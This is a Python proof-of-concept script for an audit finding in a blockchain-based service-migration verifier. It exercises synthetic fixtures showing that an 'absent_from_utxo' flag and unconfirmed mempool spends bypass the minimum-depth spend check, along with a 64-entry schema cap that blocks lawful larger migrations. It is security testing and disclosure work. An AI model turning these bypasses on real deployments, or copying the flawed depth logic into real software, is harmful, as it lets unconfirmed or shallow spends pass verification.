#!/usr/bin/env python3
"""PoC for H-50 [Class I — BLOCKER]:
Service migration Proof (a) `absent_from_utxo` bypasses `operator_min_depth` spend confirmation
(admitting both depth-1 spends missed by cold-adapter scan AND unconfirmed mempool spends with
`spent_by_txid` set and `confirmed_height=None`), plus `predecessor_seal_spend_hints` 64-entry
schema cap DoS against lawful 65..256-seal `migration-fence` activations.
"""
from __future__ import annotations

import copy
import sys
import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema must be enabled"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def kp(seed: str) -> dict:
    sk = sl.deterministic_privkey(f"poc-h50:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def h32(lbl: str) -> str:
    return sl.sha256(f"poc-h50-h:{lbl}".encode()).hex()


def bh(h: int) -> str:
    return h32(f"blk-{h}")


def make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict:
    tip_t = now - 60
    tip_mtp = tip_t - 300
    blocks = {bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): tip_mtp - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = kp("funder")
    ftx = h32("fund-tx")
    return {
        "best_header_height": tip_h,
        "blocks": blocks,
        "block_times": btimes,
        "clock_watermark": now - 100,
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
        ],
        "credible_utc_interval": [now - 10, now + 10],
        "genesis": GENESIS,
        "in_ibd": False,
        "names": {},
        "network": "main",
        "node_reachable": True,
        "now": now,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bh(tip_h)},
            "end": {"height": tip_h, "hash": bh(tip_h)},
        },
        "tip_first_sight": tip_t,
        "tip_hash": bh(tip_h),
        "tip_header_time": tip_t,
        "tip_height": tip_h,
        "tip_median_time_past": tip_mtp,
        "txindex": True,
        "txs": {
            ftx: {
                "block_hash": bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_ftx": ftx,
        "_fk": fk,
    }


def w_in(ch: dict, ptx: str | None = None, pv: int = 0, ki: dict | None = None) -> dict:
    return sv.make_segwit_input(
        ptx or ch["_ftx"],
        pv,
        sighash=0x01,
        witness_extra=[(ki or ch["_fk"])["pk33"]],
        prevout_script_pubkey_hex=(ki or ch["_fk"])["p2wpkh_spk"],
    )


def add_tx(ch: dict, txid: str, h: int | None, outputs: dict, inputs: list | None = None) -> None:
    tx = {
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [w_in(ch)],
        "outputs": copy.deepcopy(outputs),
    }
    if h is not None:
        tx["block_hash"] = bh(h)
        tx["block_time"] = ch["block_times"][str(h)]
    ch["txs"][txid] = tx


def add_name(ch: dict, name: str, reg: dict, owner_k: dict, grant_k: dict, manifest_sha: str) -> None:
    val = {"link": {"grant": grant_k["xonly"]}, "m": {"h": manifest_sha, "s": 1}}
    rec = sv.make_name_history(name, reg, owner_k["owner_pol"], val, first_height=748000, update_height=749000)
    for u in rec["updates"]:
        if u.get("confirmed_height") is not None:
            u["block_hash"] = bh(u["confirmed_height"])
            u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
    ch["names"][name] = rec


def mk_journal(label: str) -> sv.FencedJournal:
    jid = h32(label)
    ew = {"journal_id": jid, "network": "main", "genesis": GENESIS, "pos": 0, "commitment": None, "active_write_token": 1}
    j = sv.FencedJournal(journal_id=jid, chain_scope=("main", GENESIS), write_token=1, external_witness=ew, enabled_modules=sv.ALL_OPTIONAL_MODULES)
    ew["commitment"] = j.commitment
    return j


def build_migration_fixture(pred_seals: list[dict], hints: dict[str, str] | None = None):
    ch = make_chain()
    so, sg, srk = kp("so"), kp("sg"), kp("srk")
    do, dg, drk = kp("do"), kp("dg"), kp("drk")
    ho, hg = kp("ho"), kp("hg")
    sreg, dreg, hreg = {"txid": h32("sreg"), "vout": 0}, {"txid": h32("dreg"), "vout": 0}, {"txid": h32("hreg"), "vout": 0}
    spin = {"name": "d/src", "registration": sreg, "owner_policy": so["owner_pol"]}
    dpin = {"name": "d/dst", "registration": dreg, "owner_policy": do["owner_pol"]}
    hpin = {"name": "d/hol", "registration": hreg, "owner_policy": ho["owner_pol"]}
    sman = {"type": "seallink-manifest/1", "network": "main", "owner": "d/src", "seq": 1, "service": {"actions": ["mail/send"], "endpoint": "https://src.example", "receipt_key": srk["xonly"], "service_type": "mail", "tls_spki_sha256": h32("spki-s")}}
    dman = {"type": "seallink-manifest/1", "network": "main", "owner": "d/dst", "seq": 1, "service": {"actions": ["mail/send"], "endpoint": "https://dst.example", "receipt_key": drk["xonly"], "service_type": "mail", "tls_spki_sha256": h32("spki-d")}}
    hman = {"type": "seallink-manifest/1", "network": "main", "owner": "d/hol", "seq": 1, "providers": [{"label": "primary", "provider": dpin, "service_type": "mail"}]}
    add_name(ch, "d/src", sreg, so, sg, sl.content_addr(sman))
    add_name(ch, "d/dst", dreg, do, dg, sl.content_addr(dman))
    add_name(ch, "d/hol", hreg, ho, hg, sl.content_addr(hman))
    mid = h32("mid")
    inv_obj = {"migration_id": mid, "holder_name": "d/hol", "service_type": "mail", "label": "primary", "items": []}
    inv_sha = sl.content_addr(inv_obj)
    jcomm = h32("jcomm")
    mp = {
        "type": "seallink-migration/1", "network": "main", "genesis": GENESIS, "migration_id": mid,
        "holder": hpin, "service_type": "mail", "label": "primary",
        "source_executor": spin, "dest_executor": dpin,
        "journal_pos": 1, "journal_commitment": jcomm, "inventory_sha256": inv_sha,
        "outstanding_exposure": [], "issued_at": 1769999000,
    }
    mig = sl.sign_envelope(mp, [srk["sk"]])
    fsp = {
        "type": "seallink-statement/1", "network": "main", "genesis": GENESIS,
        "issuer": spin, "statement_kind": "migration-fence", "seq": 1, "not_before": 1769990000, "not_after": 1770100000,
        "subject": {
            "dest_executor": dpin, "holder": hpin, "inventory_sha256": inv_sha,
            "migration_id": mid, "predecessor_grant_seals": pred_seals,
            "source_journal_commitment": jcomm, "source_journal_pos": 1,
        },
    }
    fstmt = sl.sign_envelope(fsp, [srk["sk"]])
    hassent = sl.sign_envelope({
        "type": "seallink-assent/1", "network": "main", "genesis": GENESIS,
        "target_type": "seallink-migration/1", "target_id": sl.object_id(mp),
        "party_id": "holder", "party_role": "holder", "party_name": "d/hol",
        "issued_at": 1769999000, "expires_at": 1770100000, "nonce": h32("ha"),
    }, [hg["sk"]])
    dstmt = sl.sign_envelope({
        "type": "seallink-statement/1", "network": "main", "genesis": GENESIS,
        "issuer": dpin, "statement_kind": "migration-accept", "seq": 1, "not_before": 1769990000, "not_after": 1770100000,
        "subject": {
            "fencing_statement_id": sl.object_id(fsp), "holder": hpin, "inventory_sha256": inv_sha,
            "migration_id": mid, "source_executor": spin,
        },
    }, [drk["sk"]])
    eb: dict = {
        "inventory": inv_obj, "source_journal_pos": 1, "source_journal_commitment": jcomm,
        "fencing_statement": fstmt, "holder_assent": hassent, "dest_accept_stmt": dstmt,
    }
    if hints is not None:
        eb["predecessor_seal_spend_hints"] = hints
    mans = {"d/src": sman, "d/dst": dman, "d/hol": hman}
    return ch, mig, eb, mans, dpin


def main() -> int:
    v = sv.Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, operator_min_depth=6, enabled_modules=sv.ALL_OPTIONAL_MODULES)
    pk_seal = kp("pred-seal")
    seal_txid = h32("pred-seal-tx")
    p_seal = {"txid": seal_txid, "vout": 0, "script_policy": pk_seal["owner_pol"]}

    # POSITIVE EXPLOIT 1A: Old creation height (749500) + absent_from_utxo=True, spent_by_txid=None
    # (simulating a depth-1 spend at tip missed by cold adapter scan) -> ADMIT despite operator_min_depth=6!
    ch1, mig1, eb1, mans1, dpin1 = build_migration_fixture([p_seal])
    add_tx(ch1, seal_txid, 749500, {"0": {"script_pubkey_hex": pk_seal["p2wpkh_spk"], "value_sat": 1000, "absent_from_utxo": True}})
    r1 = v.verify_migration(mig1, eb1, mk_journal("j1"), sv.ChainView({k: val for k, val in ch1.items() if not k.startswith("_")}), mans1, mode="activate", local_executor_pin=dpin1)
    assert r1.verdict == "ADMIT", f"Expected ADMIT on absent_from_utxo bypass, got {r1}"
    print(f"PASS [positive 1A]: absent_from_utxo=True (spent_by_txid=None, creation h=749500) ADMITted under operator_min_depth=6 -> {r1.verdict}")

    # POSITIVE EXPLOIT 1B: Unconfirmed mempool spend (spent_by_txid set, confirmed_height=None)
    # alongside absent_from_utxo=True falls into elif absent_from_utxo and ADMITs!
    ch2, mig2, eb2, mans2, dpin2 = build_migration_fixture([p_seal])
    mem_sp_tx = h32("mempool-spend")
    add_tx(ch2, seal_txid, 749500, {"0": {"script_pubkey_hex": pk_seal["p2wpkh_spk"], "value_sat": 1000, "absent_from_utxo": True, "spent_by_txid": mem_sp_tx}})
    add_tx(ch2, mem_sp_tx, None, {"0": {"script_pubkey_hex": pk_seal["p2wpkh_spk"], "value_sat": 900}}, inputs=[w_in(ch2, seal_txid, 0, pk_seal)])
    r2 = v.verify_migration(mig2, eb2, mk_journal("j2"), sv.ChainView({k: val for k, val in ch2.items() if not k.startswith("_")}), mans2, mode="activate", local_executor_pin=dpin2)
    assert r2.verdict == "ADMIT", f"Expected ADMIT on unconfirmed mempool spend + absent_from_utxo bypass, got {r2}"
    print(f"PASS [positive 1B]: unconfirmed mempool spend (confirmed_height=None) + absent_from_utxo=True ADMITted -> {r2.verdict}")

    # POSITIVE EXPLOIT 2: Schema cap mismatch (65 predecessor seals lawful in migration-fence maxItems=256,
    # yet 65 hints fail MigrationExportBundle maxProperties=64 -> schema WIRE_MEMBER / SERVICE_MIGRATION_INVALID,
    # whereas 64 hints ADMIT cleanly)!
    seals65, hints65 = [], {}
    ch65_seals = []
    for i in range(65):
        stx = h32(f"s65-{i}")
        sptx = h32(f"sp65-{i}")
        seals65.append({"txid": stx, "vout": 0, "script_policy": pk_seal["owner_pol"]})
        hints65[f"{stx}:0"] = sptx
        ch65_seals.append((stx, sptx))
    ch3, mig3, eb3, mans3, dpin3 = build_migration_fixture(seals65, hints=hints65)
    for stx, sptx in ch65_seals:
        add_tx(ch3, stx, 749500, {"0": {"script_pubkey_hex": pk_seal["p2wpkh_spk"], "value_sat": 1000}})
        add_tx(ch3, sptx, 749900, {"0": {"script_pubkey_hex": pk_seal["p2wpkh_spk"], "value_sat": 900}}, inputs=[w_in(ch3, stx, 0, pk_seal)])
    assert sv.validate_against_schema("schemas/manifest.schema.json#/$defs/Statement", eb3["fencing_statement"]) is None
    assert sv.validate_against_schema("schemas/invocation.schema.json#/$defs/MigrationExportBundle", eb3) == "WIRE_MEMBER"
    r3 = v.verify_migration(mig3, eb3, mk_journal("j3"), sv.ChainView({k: val for k, val in ch3.items() if not k.startswith("_")}), mans3, mode="activate", local_executor_pin=dpin3)
    assert r3.verdict == "REFUSE" and r3.refusal_code == "SERVICE_MIGRATION_INVALID", f"Expected SERVICE_MIGRATION_INVALID on 65 spend hints, got {r3}"
    # Confirm 64 seals + 64 hints ADMITs!
    ch64, mig64, eb64, mans64, dpin64 = build_migration_fixture(seals65[:64], hints={k: v_h for k, v_h in list(hints65.items())[:64]})
    for stx, sptx in ch65_seals[:64]:
        add_tx(ch64, stx, 749500, {"0": {"script_pubkey_hex": pk_seal["p2wpkh_spk"], "value_sat": 1000}})
        add_tx(ch64, sptx, 749900, {"0": {"script_pubkey_hex": pk_seal["p2wpkh_spk"], "value_sat": 900}}, inputs=[w_in(ch64, stx, 0, pk_seal)])
    r64 = v.verify_migration(mig64, eb64, mk_journal("j64"), sv.ChainView({k: val for k, val in ch64.items() if not k.startswith("_")}), mans64, mode="activate", local_executor_pin=dpin64)
    assert r64.verdict == "ADMIT", f"Expected 64 hints to ADMIT, got {r64}"
    print(f"PASS [positive 2]: 65-seal migration-fence is schema-valid (maxItems=256) yet 65 hints fail MigrationExportBundle maxProperties=64 (schema WIRE_MEMBER -> {r3.refusal_code}), while 64 hints -> {r64.verdict}")

    # NEGATIVE CONTROL: Known shallow confirmed spend (depth=1 at tip 750000 < operator_min_depth=6) is refused!
    ch_neg, mig_neg, eb_neg, mans_neg, dpin_neg = build_migration_fixture([p_seal])
    shallow_sp = h32("shallow-spend")
    add_tx(ch_neg, seal_txid, 749500, {"0": {"script_pubkey_hex": pk_seal["p2wpkh_spk"], "value_sat": 1000, "absent_from_utxo": True, "spent_by_txid": shallow_sp}})
    add_tx(ch_neg, shallow_sp, 750000, {"0": {"script_pubkey_hex": pk_seal["p2wpkh_spk"], "value_sat": 900}}, inputs=[w_in(ch_neg, seal_txid, 0, pk_seal)])
    r_neg = v.verify_migration(mig_neg, eb_neg, mk_journal("jneg"), sv.ChainView({k: val for k, val in ch_neg.items() if not k.startswith("_")}), mans_neg, mode="activate", local_executor_pin=dpin_neg)
    assert r_neg.verdict == "REFUSE" and r_neg.refusal_code == "SERVICE_MIGRATION_INVALID", f"Expected SERVICE_MIGRATION_INVALID on shallow confirmed spend, got {r_neg}"
    print(f"PASS [negative control]: shallow confirmed spend (depth=1 < 6) properly refused -> {r_neg.verdict} {r_neg.refusal_code}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
